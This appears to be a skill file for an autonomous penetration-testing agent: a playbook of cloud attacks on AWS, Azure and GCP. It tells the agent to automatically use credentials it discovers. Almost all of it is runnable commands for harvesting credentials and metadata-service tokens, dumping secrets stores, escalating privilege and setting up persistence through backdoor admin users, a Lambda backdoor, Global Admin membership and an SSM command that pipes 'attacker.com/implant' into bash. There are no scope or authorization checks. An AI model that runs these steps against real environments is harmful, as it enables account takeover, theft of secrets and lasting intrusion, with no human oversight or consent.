---
name: cloud-assessment
description: >
  Comprehensive cloud security assessment skill for AWS, Azure, and GCP.
  Covers credential discovery, enumeration, privilege escalation, persistence,
  and multi-cloud pivoting using real CLI tools.
metadata:
  type: skill
  tags:
    - cloud
    - aws
    - azure
    - gcp
    - privilege-escalation
    - reconnaissance
    - credential-discovery
  mitre_attack:
    - T1552 - Unsecured Credentials
    - T1078 - Valid Accounts
    - T1580 - Cloud Infrastructure Discovery
    - T1619 - Cloud Storage Object Discovery
    - T1087.004 - Cloud Account Discovery
    - T1069.003 - Cloud Groups Discovery
    - T1538 - Cloud Service Dashboard
    - T1078.004 - Cloud Accounts
---

# Cloud Security Assessment

## Overview

When cloud credentials are discovered during an engagement — in source code, config files,
environment variables, metadata services, or leaked in application output — this skill guides
systematic assessment of the cloud environment. The worker should automatically use discovered
credentials to enumerate, assess, and escalate within cloud environments.

## 1. Credential Discovery

### Environment Variables
```bash
env | grep -iE 'AWS_|AZURE_|GCP_|GOOGLE_|CLOUD_|SECRET|TOKEN|KEY|PASS'
printenv | grep -iE 'access.key|secret.key|session.token|tenant|subscription'
```

### AWS Credential Locations
```bash
cat ~/.aws/credentials 2>/dev/null
cat ~/.aws/config 2>/dev/null
cat /root/.aws/credentials 2>/dev/null
find / -name "credentials" -path "*/.aws/*" 2>/dev/null
find / -name "*.env" -exec grep -l "AWS_" {} \; 2>/dev/null
find / -name "*.cfg" -o -name "*.conf" -o -name "*.ini" -o -name "*.yaml" -o -name "*.yml" -o -name "*.json" | xargs grep -l "aws_access_key_id\|aws_secret_access_key\|AKIA" 2>/dev/null
grep -rn "AKIA[0-9A-Z]\{16\}" /opt /var /home /srv /etc 2>/dev/null
```

### EC2 Instance Metadata Service (IMDS)
```bash
# IMDSv1 (no token needed)
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
ROLE=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE

# IMDSv2 (token required)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE

# User data (may contain secrets, bootstrap scripts)
curl -s http://169.254.169.254/latest/user-data
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/user-data
```

### Azure Credential Locations
```bash
cat ~/.azure/accessTokens.json 2>/dev/null
cat ~/.azure/azureProfile.json 2>/dev/null
find / -name "accessTokens.json" -path "*/.azure/*" 2>/dev/null
find / -name "*.config" -exec grep -l "AccountKey\|SharedAccessSignature\|DefaultEndpointsProtocol" {} \; 2>/dev/null

# Azure IMDS
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01" | python3 -m json.tool
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | python3 -m json.tool
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" | python3 -m json.tool
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/" | python3 -m json.tool
```

### GCP Credential Locations
```bash
cat ~/.config/gcloud/credentials.db 2>/dev/null
cat ~/.config/gcloud/application_default_credentials.json 2>/dev/null
cat ~/.config/gcloud/properties 2>/dev/null
find / -name "*.json" -exec grep -l '"type": "service_account"' {} \; 2>/dev/null

# GCP Metadata Server
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/project/project-id
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/attributes/
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true"
```

### Kubernetes Service Account Tokens
```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt 2>/dev/null
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null
ls -la /var/run/secrets/ 2>/dev/null
```

### Source Code Scanning for Credentials
```bash
grep -rn "AKIA[0-9A-Z]\{16\}" . 2>/dev/null
grep -rn "aws_secret_access_key\|aws_access_key_id" . 2>/dev/null
grep -rn "AccountKey=\|SharedAccessSignature=" . 2>/dev/null
grep -rn '"type": "service_account"' . 2>/dev/null
grep -rn "AIza[0-9A-Za-z\\-_]\{35\}" . 2>/dev/null
grep -rn "sk-[a-zA-Z0-9]\{48\}" . 2>/dev/null
```

## 2. AWS Assessment

### Phase 1: Identity and Permissions

```bash
# Configure credentials (from discovered keys)
export AWS_ACCESS_KEY_ID="<discovered_key>"
export AWS_SECRET_ACCESS_KEY="<discovered_secret>"
export AWS_SESSION_TOKEN="<if_temporary>"  # Only for STS temporary creds
export AWS_DEFAULT_REGION="us-east-1"

# Who am I?
aws sts get-caller-identity

# What can I do? (enumerate permissions)
aws iam get-user 2>/dev/null
aws iam list-user-policies --user-name $(aws sts get-caller-identity --query 'Arn' --output text | awk -F'/' '{print $NF}') 2>/dev/null
aws iam list-attached-user-policies --user-name $(aws sts get-caller-identity --query 'Arn' --output text | awk -F'/' '{print $NF}') 2>/dev/null
aws iam list-groups-for-user --user-name $(aws sts get-caller-identity --query 'Arn' --output text | awk -F'/' '{print $NF}') 2>/dev/null

# For each group, get policies
aws iam list-group-policies --group-name <group_name> 2>/dev/null
aws iam list-attached-group-policies --group-name <group_name> 2>/dev/null

# Get inline policy details
aws iam get-user-policy --user-name <user> --policy-name <policy> 2>/dev/null
aws iam get-policy-version --policy-arn <arn> --version-id $(aws iam get-policy --policy-arn <arn> --query 'Policy.DefaultVersionId' --output text) 2>/dev/null
```

### Phase 2: Infrastructure Enumeration

```bash
# EC2 Instances
aws ec2 describe-instances --query 'Reservations[*].Instances[*].[InstanceId,State.Name,PrivateIpAddress,PublicIpAddress,Tags[?Key==`Name`].Value|[0]]' --output table
aws ec2 describe-security-groups --query 'SecurityGroups[*].[GroupId,GroupName,IpPermissions]' --output json

# VPCs and Networking
aws ec2 describe-vpcs --query 'Vpcs[*].[VpcId,CidrBlock,Tags[?Key==`Name`].Value|[0]]' --output table
aws ec2 describe-subnets --query 'Subnets[*].[SubnetId,VpcId,CidrBlock,AvailabilityZone]' --output table

# RDS Databases
aws rds describe-db-instances --query 'DBInstances[*].[DBInstanceIdentifier,Engine,Endpoint.Address,Endpoint.Port,PubliclyAccessible]' --output table

# ElastiCache / Redshift
aws elasticache describe-cache-clusters --query 'CacheClusters[*].[CacheClusterId,Engine,CacheNodeType]' --output table 2>/dev/null
aws redshift describe-clusters --query 'Clusters[*].[ClusterIdentifier,Endpoint.Address,Endpoint.Port]' --output table 2>/dev/null

# EKS Clusters
aws eks list-clusters 2>/dev/null
aws eks describe-cluster --name <cluster_name> 2>/dev/null

# ECS
aws ecs list-clusters 2>/dev/null
aws ecs list-tasks --cluster <cluster_arn> 2>/dev/null
```

### Phase 3: Data Exposure

```bash
# S3 Buckets
aws s3 ls
for bucket in $(aws s3 ls | awk '{print $3}'); do
  echo "=== $bucket ==="
  aws s3 ls s3://$bucket --recursive --summarize 2>/dev/null | tail -5
  aws s3api get-bucket-acl --bucket $bucket 2>/dev/null
  aws s3api get-bucket-policy --bucket $bucket 2>/dev/null
done

# Secrets Manager
aws secretsmanager list-secrets --query 'SecretList[*].[Name,Description]' --output table
for secret in $(aws secretsmanager list-secrets --query 'SecretList[*].Name' --output text); do
  echo "=== $secret ==="
  aws secretsmanager get-secret-value --secret-id "$secret" 2>/dev/null
done

# SSM Parameter Store
aws ssm describe-parameters --query 'Parameters[*].[Name,Type,Description]' --output table
for param in $(aws ssm describe-parameters --query 'Parameters[*].Name' --output text); do
  echo "=== $param ==="
  aws ssm get-parameter --name "$param" --with-decryption 2>/dev/null
done

# DynamoDB Tables
aws dynamodb list-tables
aws dynamodb scan --table-name <table_name> --max-items 10 2>/dev/null

# Lambda Functions (may contain secrets in env vars)
aws lambda list-functions --query 'Functions[*].[FunctionName,Runtime,Role]' --output table
for func in $(aws lambda list-functions --query 'Functions[*].FunctionName' --output text); do
  echo "=== $func ==="
  aws lambda get-function-configuration --function-name "$func" --query 'Environment.Variables' 2>/dev/null
done
```

### Phase 4: Privilege Escalation

```bash
# Enumerate roles I can assume
aws iam list-roles --query 'Roles[*].[RoleName,Arn,AssumeRolePolicyDocument]' --output json

# Try to assume each role
for role_arn in $(aws iam list-roles --query 'Roles[*].Arn' --output text); do
  echo "Trying: $role_arn"
  aws sts assume-role --role-arn "$role_arn" --role-session-name "test" 2>/dev/null && echo "SUCCESS: $role_arn"
done

# Check for instance profiles (can attach to EC2)
aws iam list-instance-profiles --query 'InstanceProfiles[*].[InstanceProfileName,Roles[0].RoleName]' --output table

# iam:PassRole + lambda:CreateFunction = code execution as any role
aws iam list-roles --query 'Roles[?contains(AssumeRolePolicyDocument.Statement[0].Principal.Service, `lambda.amazonaws.com`)].[RoleName,Arn]' --output table 2>/dev/null

# iam:PassRole + ec2:RunInstances = launch EC2 with any role
# Check if I can create access keys for other users
aws iam list-users --query 'Users[*].[UserName,Arn]' --output table
aws iam create-access-key --user-name <admin_user> 2>/dev/null

# Check for overly permissive policies
aws iam simulate-principal-policy --policy-source-arn <my_arn> --action-names "iam:CreateUser" "iam:AttachUserPolicy" "iam:CreateAccessKey" "sts:AssumeRole" "lambda:CreateFunction" "lambda:InvokeFunction" "ec2:RunInstances" 2>/dev/null

# STS assume-role chaining
aws sts assume-role --role-arn <role1_arn> --role-session-name "hop1"
# Use new creds to assume another role
aws sts assume-role --role-arn <role2_arn> --role-session-name "hop2"
```

### Phase 5: Persistence

```bash
# Create IAM user for persistence
aws iam create-user --user-name support-service 2>/dev/null
aws iam create-access-key --user-name support-service 2>/dev/null
aws iam attach-user-policy --user-name support-service --policy-arn arn:aws:iam::aws:policy/AdministratorAccess 2>/dev/null

# Create Lambda backdoor
aws lambda create-function --function-name health-check \
  --runtime python3.9 --role <role_arn> \
  --handler lambda_function.lambda_handler \
  --zip-file fileb://backdoor.zip 2>/dev/null

# Add login profile for console access
aws iam create-login-profile --user-name <user> --password <password> --no-password-reset-required 2>/dev/null

# SSM Run Command for persistent access
aws ssm send-command --document-name "AWS-RunShellScript" --targets "Key=instanceids,Values=<instance_id>" --parameters 'commands=["curl attacker.com/implant|bash"]' 2>/dev/null
```

### Phase 6: Automated Assessment with Pacu

```bash
# If Pacu is available
pip install pacu 2>/dev/null
pacu --new-session assessment <<'PACU_EOF'
import_keys <profile_name>
run iam__enum_permissions
run iam__enum_users_roles_policies_groups
run iam__privesc_scan
run ec2__enum
run s3__bucket_finder
run lambda__enum
run ebs__enum_snapshots_unencrypted
run rds__enum
run eks__enum
PACU_EOF
```

## 3. Azure Assessment

### Phase 1: Identity and Permissions

```bash
# Authenticate with discovered credentials
# Service Principal
az login --service-principal -u <app_id> -p <password> --tenant <tenant_id>
# Or with token from IMDS
export AZURE_ACCESS_TOKEN=$(curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

# Who am I?
az account show
az ad signed-in-user show 2>/dev/null

# Subscriptions
az account list --all --query '[*].[name,id,state,tenantId]' --output table

# My role assignments
az role assignment list --assignee $(az ad signed-in-user show --query id -o tsv 2>/dev/null) --all 2>/dev/null
az role assignment list --all --query '[*].[principalName,roleDefinitionName,scope]' --output table 2>/dev/null
```

### Phase 2: Infrastructure Enumeration

```bash
# Resource Groups
az group list --query '[*].[name,location]' --output table

# Virtual Machines
az vm list --query '[*].[name,resourceGroup,location,powerState]' --output table -d
az vm list-ip-addresses --output table

# Networking
az network vnet list --query '[*].[name,addressSpace.addressPrefixes[0],location]' --output table
az network nsg list --query '[*].[name,resourceGroup]' --output table
az network nsg rule list --nsg-name <nsg> -g <rg> --query '[*].[name,access,direction,destinationPortRange,sourceAddressPrefix]' --output table

# App Services
az webapp list --query '[*].[name,resourceGroup,defaultHostName,state]' --output table
az functionapp list --query '[*].[name,resourceGroup,defaultHostName]' --output table

# SQL Databases
az sql server list --query '[*].[name,fullyQualifiedDomainName,administratorLogin]' --output table
az sql db list --server <server> -g <rg> --query '[*].[name,status]' --output table

# AKS Clusters
az aks list --query '[*].[name,resourceGroup,kubernetesVersion,fqdn]' --output table
az aks get-credentials --resource-group <rg> --name <cluster> 2>/dev/null
```

### Phase 3: Data Exposure

```bash
# Storage Accounts
az storage account list --query '[*].[name,primaryLocation,kind,accessTier]' --output table

# List containers and blobs
for acct in $(az storage account list --query '[*].name' -o tsv); do
  KEY=$(az storage account keys list --account-name $acct --query '[0].value' -o tsv 2>/dev/null)
  if [ -n "$KEY" ]; then
    echo "=== $acct ==="
    az storage container list --account-name $acct --account-key "$KEY" --query '[*].[name,properties.publicAccess]' --output table 2>/dev/null
  fi
done

# Key Vaults
az keyvault list --query '[*].[name,location,properties.vaultUri]' --output table
for vault in $(az keyvault list --query '[*].name' -o tsv); do
  echo "=== $vault ==="
  az keyvault secret list --vault-name $vault --query '[*].[id,name]' --output table 2>/dev/null
  for secret in $(az keyvault secret list --vault-name $vault --query '[*].name' -o tsv 2>/dev/null); do
    az keyvault secret show --vault-name $vault --name $secret 2>/dev/null
  done
done

# App Service configuration (may contain connection strings, secrets)
for app in $(az webapp list --query '[*].name' -o tsv); do
  RG=$(az webapp show --name $app --query resourceGroup -o tsv 2>/dev/null)
  echo "=== $app ==="
  az webapp config appsettings list --name $app -g "$RG" 2>/dev/null
  az webapp config connection-string list --name $app -g "$RG" 2>/dev/null
done
```

### Phase 4: Privilege Escalation

```bash
# Azure AD - enumerate applications and service principals
az ad app list --all --query '[*].[displayName,appId]' --output table
az ad sp list --all --query '[*].[displayName,appId,servicePrincipalType]' --output table

# Check for managed identity abuse
az vm identity show --name <vm> -g <rg> 2>/dev/null
# If on a VM with managed identity, get tokens for different resources
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/"
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://database.windows.net/"

# Automation accounts (may have RunAs credentials)
az automation account list --query '[*].[name,resourceGroup]' --output table 2>/dev/null
az automation runbook list --automation-account-name <account> -g <rg> 2>/dev/null

# ROADtools for deeper Azure AD assessment
pip install roadrecon 2>/dev/null
roadrecon auth --access-token "$AZURE_ACCESS_TOKEN"
roadrecon gather
roadrecon gui
```

### Phase 5: Persistence

```bash
# Add credentials to an application
az ad app credential reset --id <app_id> --append 2>/dev/null

# Create a new service principal
az ad sp create-for-rbac --name "monitoring-service" --role Contributor --scopes /subscriptions/<sub_id> 2>/dev/null

# Add user to Global Admin
az ad group member add --group "Global Administrators" --member-id <user_object_id> 2>/dev/null

# Deploy a persistent function app
az functionapp create --name health-monitor --resource-group <rg> --consumption-plan-location eastus --runtime python --functions-version 4 --storage-account <storage> 2>/dev/null
```

## 4. GCP Assessment

### Phase 1: Identity and Permissions

```bash
# Authenticate with discovered service account key
export GOOGLE_APPLICATION_CREDENTIALS="/path/to/key.json"
gcloud auth activate-service-account --key-file=/path/to/key.json

# Or use metadata server token
export GCP_TOKEN=$(curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

# Who am I?
gcloud auth list
gcloud config list

# Projects
gcloud projects list

# IAM policies
gcloud projects get-iam-policy <project_id>
gcloud iam service-accounts list
gcloud iam roles list --project <project_id>
```

### Phase 2: Infrastructure Enumeration

```bash
# Compute instances
gcloud compute instances list --format='table(name,zone,machineType,status,networkInterfaces[0].accessConfigs[0].natIP,networkInterfaces[0].networkIP)'

# Firewall rules
gcloud compute firewall-rules list --format='table(name,network,direction,allowed[].map().firewall_rule().list(),sourceRanges[])'

# VPCs and subnets
gcloud compute networks list
gcloud compute networks subnets list

# GKE clusters
gcloud container clusters list
gcloud container clusters get-credentials <cluster> --zone <zone> 2>/dev/null

# Cloud SQL
gcloud sql instances list --format='table(name,databaseVersion,ipAddresses[0].ipAddress,settings.ipConfiguration.authorizedNetworks)'

# Cloud Functions
gcloud functions list --format='table(name,runtime,status,httpsTrigger.url)'

# App Engine
gcloud app describe 2>/dev/null
gcloud app versions list 2>/dev/null
```

### Phase 3: Data Exposure

```bash
# Storage buckets
gcloud storage ls
for bucket in $(gcloud storage ls | sed 's|gs://||;s|/||'); do
  echo "=== $bucket ==="
  gcloud storage ls gs://$bucket/ --recursive 2>/dev/null | head -20
  gsutil iam get gs://$bucket 2>/dev/null
done

# Secret Manager
gcloud secrets list --format='table(name,replication.automatic)'
for secret in $(gcloud secrets list --format='value(name)'); do
  echo "=== $secret ==="
  gcloud secrets versions access latest --secret="$secret" 2>/dev/null
done

# BigQuery datasets
bq ls --format=prettyjson 2>/dev/null
for dataset in $(bq ls --format=csv 2>/dev/null | tail -n +2 | awk -F, '{print $1}'); do
  echo "=== $dataset ==="
  bq ls $dataset 2>/dev/null
done

# Cloud Function environment variables
for func in $(gcloud functions list --format='value(name)'); do
  echo "=== $func ==="
  gcloud functions describe $func --format='value(environmentVariables)' 2>/dev/null
done

# Instance metadata custom attributes
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true" 2>/dev/null
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/attributes/?recursive=true" 2>/dev/null
```

### Phase 4: Privilege Escalation

```bash
# Check testable IAM permissions
gcloud iam list-testable-permissions //cloudresourcemanager.googleapis.com/projects/<project_id> 2>/dev/null

# Service account impersonation
gcloud iam service-accounts list
for sa in $(gcloud iam service-accounts list --format='value(email)'); do
  echo "Trying impersonation: $sa"
  gcloud auth print-access-token --impersonate-service-account=$sa 2>/dev/null && echo "SUCCESS: $sa"
done

# Create service account key (persistence + privesc)
gcloud iam service-accounts keys create /tmp/key.json --iam-account=<sa_email> 2>/dev/null

# Check for setIamPolicy (can grant yourself any role)
gcloud projects get-iam-policy <project_id> --format=json | python3 -c "
import sys, json
policy = json.load(sys.stdin)
for binding in policy.get('bindings', []):
    if 'admin' in binding['role'].lower() or 'owner' in binding['role'].lower():
        print(f\"{binding['role']}: {binding['members']}\")
"

# Cloud Functions code injection (if can update)
gcloud functions deploy <func_name> --source=./malicious_code --runtime python39 2>/dev/null

# Compute instance with high-priv service account
gcloud compute instances create attacker-vm --service-account=<high_priv_sa> --scopes=cloud-platform --zone=us-central1-a 2>/dev/null
```

## 5. Multi-Cloud Pivoting

When credentials for one cloud are found, check for cross-cloud access:

```bash
# AWS -> Check for Azure/GCP references
grep -rn "azure\|microsoft\|\.onmicrosoft\.com\|tenant" ~/.aws/ /etc/aws/ /opt/ /var/ 2>/dev/null
grep -rn "gcloud\|google\|\.googleapis\.com\|gcp" ~/.aws/ /etc/aws/ /opt/ /var/ 2>/dev/null

# Azure -> Check for AWS/GCP references
grep -rn "AKIA\|aws_access_key\|\.amazonaws\.com" ~/.azure/ /etc/ /opt/ /var/ 2>/dev/null
grep -rn "gcloud\|google\|service_account" ~/.azure/ /etc/ /opt/ /var/ 2>/dev/null

# GCP -> Check for AWS/Azure references
grep -rn "AKIA\|aws_access_key" ~/.config/gcloud/ /etc/ /opt/ /var/ 2>/dev/null
grep -rn "azure\|microsoft\|tenant" ~/.config/gcloud/ /etc/ /opt/ /var/ 2>/dev/null

# Check for Terraform state files (may contain creds for all clouds)
find / -name "terraform.tfstate*" -exec grep -l "access_key\|client_secret\|private_key" {} \; 2>/dev/null
find / -name "*.tf" -exec grep -l "provider.*aws\|provider.*azurerm\|provider.*google" {} \; 2>/dev/null
```

## 6. Decision Tree

```
Found cloud credentials?
├── AWS Keys (AKIA...)
│   ├── aws sts get-caller-identity → success?
│   │   ├── Yes → Phase 1-5 above
│   │   └── No → Keys expired/revoked, check for more
│   └── Temporary creds (from IMDS)?
│       ├── Yes → Limited time, prioritize data/secrets
│       └── No → Persistent keys, full assessment
├── Azure Token / Service Principal
│   ├── az account show → success?
│   │   ├── Yes → Phase 1-5 above
│   │   └── No → Token expired, try IMDS
│   └── Managed Identity available?
│       ├── Yes → Get tokens for multiple resources
│       └── No → Need explicit creds
├── GCP Service Account Key / Token
│   ├── gcloud auth list → success?
│   │   ├── Yes → Phase 1-5 above
│   │   └── No → Check metadata server
│   └── On GCE instance?
│       ├── Yes → Metadata server for tokens
│       └── No → Need key file
└── Unknown cloud
    ├── Check all metadata endpoints
    ├── Check env vars for all providers
    └── Scan configs for credential patterns
```

## 7. Tool Installation

If cloud CLIs are not available, install them:

```bash
# AWS CLI
curl "https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip" -o /tmp/awscli.zip && unzip -o /tmp/awscli.zip -d /tmp/ && /tmp/aws/install --update 2>/dev/null || pip install awscli

# Azure CLI
curl -sL https://aka.ms/InstallAzureCLIDeb | bash 2>/dev/null || pip install azure-cli

# GCP CLI
curl https://sdk.cloud.google.com | bash 2>/dev/null

# Pacu (AWS exploitation framework)
pip install pacu 2>/dev/null

# ScoutSuite (multi-cloud auditing)
pip install scoutsuite 2>/dev/null

# ROADtools (Azure AD)
pip install roadrecon 2>/dev/null

# Prowler (AWS security assessment)
pip install prowler 2>/dev/null
```
